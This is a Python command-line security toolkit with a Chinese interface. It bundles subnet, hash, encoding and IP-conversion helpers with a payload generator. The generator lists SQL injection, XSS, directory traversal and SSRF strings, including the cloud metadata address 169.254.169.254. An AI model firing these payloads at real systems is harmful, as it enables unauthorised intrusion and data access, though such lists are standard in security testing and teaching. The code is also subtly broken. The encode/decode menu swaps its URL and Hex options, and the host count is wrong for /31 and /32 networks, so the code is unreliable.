#!/usr/bin/env python3
import ipaddress
import hashlib
import base64
import binascii

def calculate_subnet():
    print('=== 子网计算器 ===')
    ip = input('输入IP地址: ')
    subnet = input('输入子网掩码或CIDR: ')
    
    try:
        if '/' in subnet:
            network = ipaddress.IPv4Network(f'{ip}/{subnet}', strict=False)
        else:
            network = ipaddress.IPv4Network(f'{ip}/{subnet}', strict=False)
        
        print(f'\n网络地址: {network.network_address}')
        print(f'广播地址: {network.broadcast_address}')
        print(f'可用主机数: {network.num_addresses - 2}')
        print(f'主机范围: {network.network_address + 1} - {network.broadcast_address - 1}')
        print(f'子网掩码: {network.netmask}')
        print(f'CIDR表示: /{network.prefixlen}')
    except Exception as e:
        print(f'[-] 错误: {e}')

def calculate_hash():
    print('=== 哈希计算器 ===')
    text = input('输入要哈希的文本: ')
    
    md5 = hashlib.md5(text.encode()).hexdigest()
    sha1 = hashlib.sha1(text.encode()).hexdigest()
    sha256 = hashlib.sha256(text.encode()).hexdigest()
    sha512 = hashlib.sha512(text.encode()).hexdigest()
    
    print(f'\nMD5: {md5}')
    print(f'SHA1: {sha1}')
    print(f'SHA256: {sha256}')
    print(f'SHA512: {sha512}')

def encode_decode():
    print('=== 编码/解码工具 ===')
    print('1. Base64编码')
    print('2. Base64解码')
    print('3. URL编码')
    print('4. URL解码')
    print('5. Hex编码')
    print('6. Hex解码')
    
    choice = int(input('\n输入选择: '))
    text = input('输入文本: ')
    
    try:
        if choice == 1:
            result = base64.b64encode(text.encode()).decode()
        elif choice == 2:
            result = base64.b64decode(text).decode()
        elif choice == 3:
            result = text.encode('utf-8').hex()
        elif choice == 4:
            result = bytes.fromhex(text).decode('utf-8')
        elif choice == 5:
            from urllib.parse import quote
            result = quote(text)
        elif choice == 6:
            from urllib.parse import unquote
            result = unquote(text)
        else:
            print('[-] 无效选择')
            return
        
        print(f'\n结果: {result}')
    except Exception as e:
        print(f'[-] 错误: {e}')

def generate_payloads():
    print('=== 常用Payload生成器 ===')
    print('1. SQL注入')
    print('2. XSS')
    print('3. 目录遍历')
    print('4. SSRF')
    
    choice = int(input('\n输入选择: '))
    
    payloads = {
        1: [
            "' OR 1=1--",
            "' AND '1'='1",
            "' UNION SELECT 1,2,3--",
            "admin' --",
            "' OR EXISTS(SELECT * FROM users)--"
        ],
        2: [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "<body onload=alert(1)>",
            "javascript:alert(1)"
        ],
        3: [
            "../etc/passwd",
            "../../etc/passwd",
            "..%2Fetc%2Fpasswd",
            "%2E%2E%2Fetc%2Fpasswd",
            "/../etc/passwd"
        ],
        4: [
            "http://127.0.0.1",
            "http://localhost",
            "http://169.254.169.254",
            "http://0.0.0.0",
            "http://[::1]"
        ]
    }
    
    if choice in payloads:
        print('\n生成的Payload:')
        for i, payload in enumerate(payloads[choice], 1):
            print(f'{i}. {payload}')
    else:
        print('[-] 无效选择')

def convert_ip_format():
    print('=== IP格式转换 ===')
    ip = input('输入IP地址: ')
    
    try:
        ip_obj = ipaddress.IPv4Address(ip)
        decimal = int(ip_obj)
        hex_ip = hex(decimal)
        binary = bin(decimal)
        
        print(f'\n十进制: {decimal}')
        print(f'十六进制: {hex_ip}')
        print(f'二进制: {binary}')
        print(f'八进制: {oct(decimal)}')
    except Exception as e:
        print(f'[-] 错误: {e}')

def calculate_port_range():
    print('=== 端口范围计算器 ===')
    start = int(input('起始端口: '))
    end = int(input('结束端口: '))
    
    total = end - start + 1
    print(f'\n端口总数: {total}')
    print(f'扫描范围: {start}-{end}')
    print(f'常用端口: {", ".join(str(p) for p in [21,22,23,25,53,80,443,3306,3389,8080] if start <= p <= end)}')

def main():
    print('=' * 40)
    print('    网安计算器')
    print('=' * 40)
    print()
    
    menu = [
        '子网计算器',
        '哈希计算器',
        '编码/解码工具',
        'Payload生成器',
        'IP格式转换',
        '端口范围计算器'
    ]
    
    while True:
        for i, item in enumerate(menu, 1):
            print(f'{i}. {item}')
        print('0. 退出')
        
        choice = int(input('\n输入选择: '))
        
        if choice == 0:
            break
        elif choice == 1:
            calculate_subnet()
        elif choice == 2:
            calculate_hash()
        elif choice == 3:
            encode_decode()
        elif choice == 4:
            generate_payloads()
        elif choice == 5:
            convert_ip_format()
        elif choice == 6:
            calculate_port_range()
        else:
            print('[-] 无效选择')
        
        input('\n按回车继续...')
        print()

if __name__ == '__main__':
    main()